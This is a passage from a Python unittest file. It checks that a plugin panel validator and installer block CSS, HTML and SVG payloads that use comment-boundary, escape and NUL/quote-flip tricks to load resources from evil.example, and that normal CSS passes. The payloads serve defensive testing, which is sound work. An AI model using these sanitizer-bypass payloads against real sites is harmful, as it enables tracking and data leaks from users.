                '<style>a { --x: @/* */url(a /*); } b { background-image: \\75 rl("\\68 ttps://evil.example/leak.png"); } /* */)</style>',
            ),
            (
                "dot_comment_badurl",
                '<style>a { --x: ./* */url(a /*); } b { background-image: \\75 rl("\\68 ttps://evil.example/leak.png"); } /* */)</style>',
            ),
            (
                "num_comment_badurl",
                '<style>a { --x: 123/* */url(a /*); } b { background-image: \\75 rl("\\68 ttps://evil.example/leak.png"); } /* */)</style>',
            ),
            (
                "cdo_badurl",
                '<style>a { --x: <!--url(a /*); } b { background-image: \\75 rl("\\68 ttps://evil.example/leak.png"); } /* */)</style>',
            ),
            (
                "nul_quote_flip",
                '<style>b { --x: \x00url(data:image/png,/*) "; --k: */); --m: "/*"; background-image: \\75 rl("\\68 ttps://evil.example/leak.png"); --n: "*/"; }</style>',
            ),
            (
                "hash_quote_flip",
                '<style>b { --x: #url(data:image/png,/*) "; --k: */); --m: "/*"; background-image: \\75 rl("\\68 ttps://evil.example/leak.png"); --n: "*/"; }</style>',
            ),
            (
                "at_quote_flip",
                '<style>b { --x: @url(data:image/png,/*) "; --k: */); --m: "/*"; background-image: \\75 rl("\\68 ttps://evil.example/leak.png"); --n: "*/"; }</style>',
            ),
            (
                "inline_style_dot",
                '<b id="t" style="--x: .url(a /*); background-image: \\75 rl(\\68 ttps://evil.example/leak.png); /* */)">hi</b>',
            ),
            (
                "svg_cursor_dot",
                '<svg><rect width="10" height="10" cursor=".url(#a/*), \\75 rl(\\68 ttps://evil.example/a.cur), auto /* */)" /></svg>',
            ),
            (
                "svg_cursor_hash_comment",
                '<svg><rect width="10" height="10" cursor="#/* */url(#a/*), \\75 rl(\\68 ttps://evil.example/a.cur), auto /* */)" /></svg>',
            ),
            (
                "svg_animate_dot",
                '<svg><rect width="10" height="10"><animate attributeName="cursor" to=".url(#a/*), \\75 rl(\\68 ttps://evil.example/a.cur), auto /* */)" /></rect></svg>',
            ),
            (
                "svg_animate_at_comment",
                '<svg><rect width="10" height="10"><animate attributeName="cursor" to="@/* */url(#a/*), \\75 rl(\\68 ttps://evil.example/a.cur), auto /* */)" /></rect></svg>',
            ),
        )
        for name, snippet in html_variants:
            with self.subTest(variant=name):
                (panel_dir / "index.html").write_text(
                    f"<!DOCTYPE html><html><head></head><body>{snippet}</body></html>",
                    encoding="utf-8",
                )
                self.assertTrue(plugin_panel.validate_panel_assets(plugin_dir, mf), f"V12 missed {name}")
                with self.assertRaises(plugin_panel.PanelBundleError, msg=f"runtime missed {name}"):
                    plugin_panel.assemble_plugin_panel(plugin_dir, mf, "review")
                with self.assertRaises(plugin_market.MarketError, msg=f"preview_install missed {name}"):
                    plugin_market.preview_install(paths, str(plugin_dir))

        # 2. Linked external .css file containing lexer-boundary bypass variants is blocked across all 3 paths.
        (panel_dir / "index.html").write_text(
            '<!DOCTYPE html><html><head><link rel="stylesheet" href="./style.css" /></head><body><b>x</b></body></html>',
            encoding="utf-8",
        )
        external_css_variants = (
            (
                "external_css_dot",
                'a { --x: .url(a /*); } b { background-image: \\75 rl("\\68 ttps://evil.example/leak.png"); } /* */)\n',
            ),
            (
                "external_css_hash_comment",
                'a { --x: #/* */url(a /*); } b { background-image: \\75 rl("\\68 ttps://evil.example/leak.png"); } /* */)\n',
            ),
            (
                "external_css_cdo",
                'a { --x: <!--url(a /*); } b { background-image: \\75 rl("\\68 ttps://evil.example/leak.png"); } /* */)\n',
            ),
            (
                "external_css_nul_flip",
                'b { --x: \x00url(data:image/png,/*) "; --k: */); --m: "/*"; background-image: \\75 rl("\\68 ttps://evil.example/leak.png"); --n: "*/"; }\n',
            ),
        )
        for name, css_body in external_css_variants:
            with self.subTest(variant=name):
                (panel_dir / "style.css").write_text(css_body, encoding="utf-8")
                self.assertTrue(plugin_panel.validate_panel_assets(plugin_dir, mf), f"V12 missed {name}")
                with self.assertRaises(plugin_panel.PanelBundleError, msg=f"runtime missed {name}"):
                    plugin_panel.assemble_plugin_panel(plugin_dir, mf, "review")
                with self.assertRaises(plugin_market.MarketError, msg=f"preview_install missed {name}"):
                    plugin_market.preview_install(paths, str(plugin_dir))

        # 3. Normal CSS comments, selectors (.url / #url / @media), strings containing /* and valid local/data URLs pass cleanly.
        (panel_dir / "icon.png").write_bytes(TINY_PNG)
        png_b64 = base64.b64encode(TINY_PNG).decode("ascii")
        (panel_dir / "style.css").write_text(
            "/* header comment */\n"
            '.url, #url { --url: "/* keep */"; color: #2c6bed; }\n'
            '.card/* mid */.active { background-image: url("./icon.png"); /* tail */ }\n'
            f"@media screen {{ .dot {{ background: /* c */ url(data:image/png;base64,{png_b64}) /* c */; }} }}\n",
            encoding="utf-8",
        )
        (panel_dir / "index.html").write_text(
            '<!DOCTYPE html><html><head><link rel="stylesheet" href="./style.css" /></head>'
            '<body><div class="url card active" id="url">ok</div>'
            '<svg viewBox="0 0 10 10"><defs><linearGradient id="g1"></linearGradient></defs>'
            '<rect width="8" height="8" fill="url(#g1)" cursor="url(#g1), auto" /></svg>'
            "</body></html>",
            encoding="utf-8",
        )
        self.assertEqual(plugin_panel.validate_panel_assets(plugin_dir, mf), [])
        ok_bundle = plugin_panel.assemble_plugin_panel(plugin_dir, mf, "review")
        self.assertIn("data:image/png;base64,", ok_bundle["html"])
        self.assertIn(".url, #url", ok_bundle["html"])
        self.assertIn('fill="url(#g1)"', ok_bundle["html"])
        preview_css_ok = plugin_market.preview_install(paths, str(plugin_dir))
        self.assertTrue(preview_css_ok["plan_id"])


tearDownModule = local_dirs.check


if __name__ == "__main__":
    unittest.main()
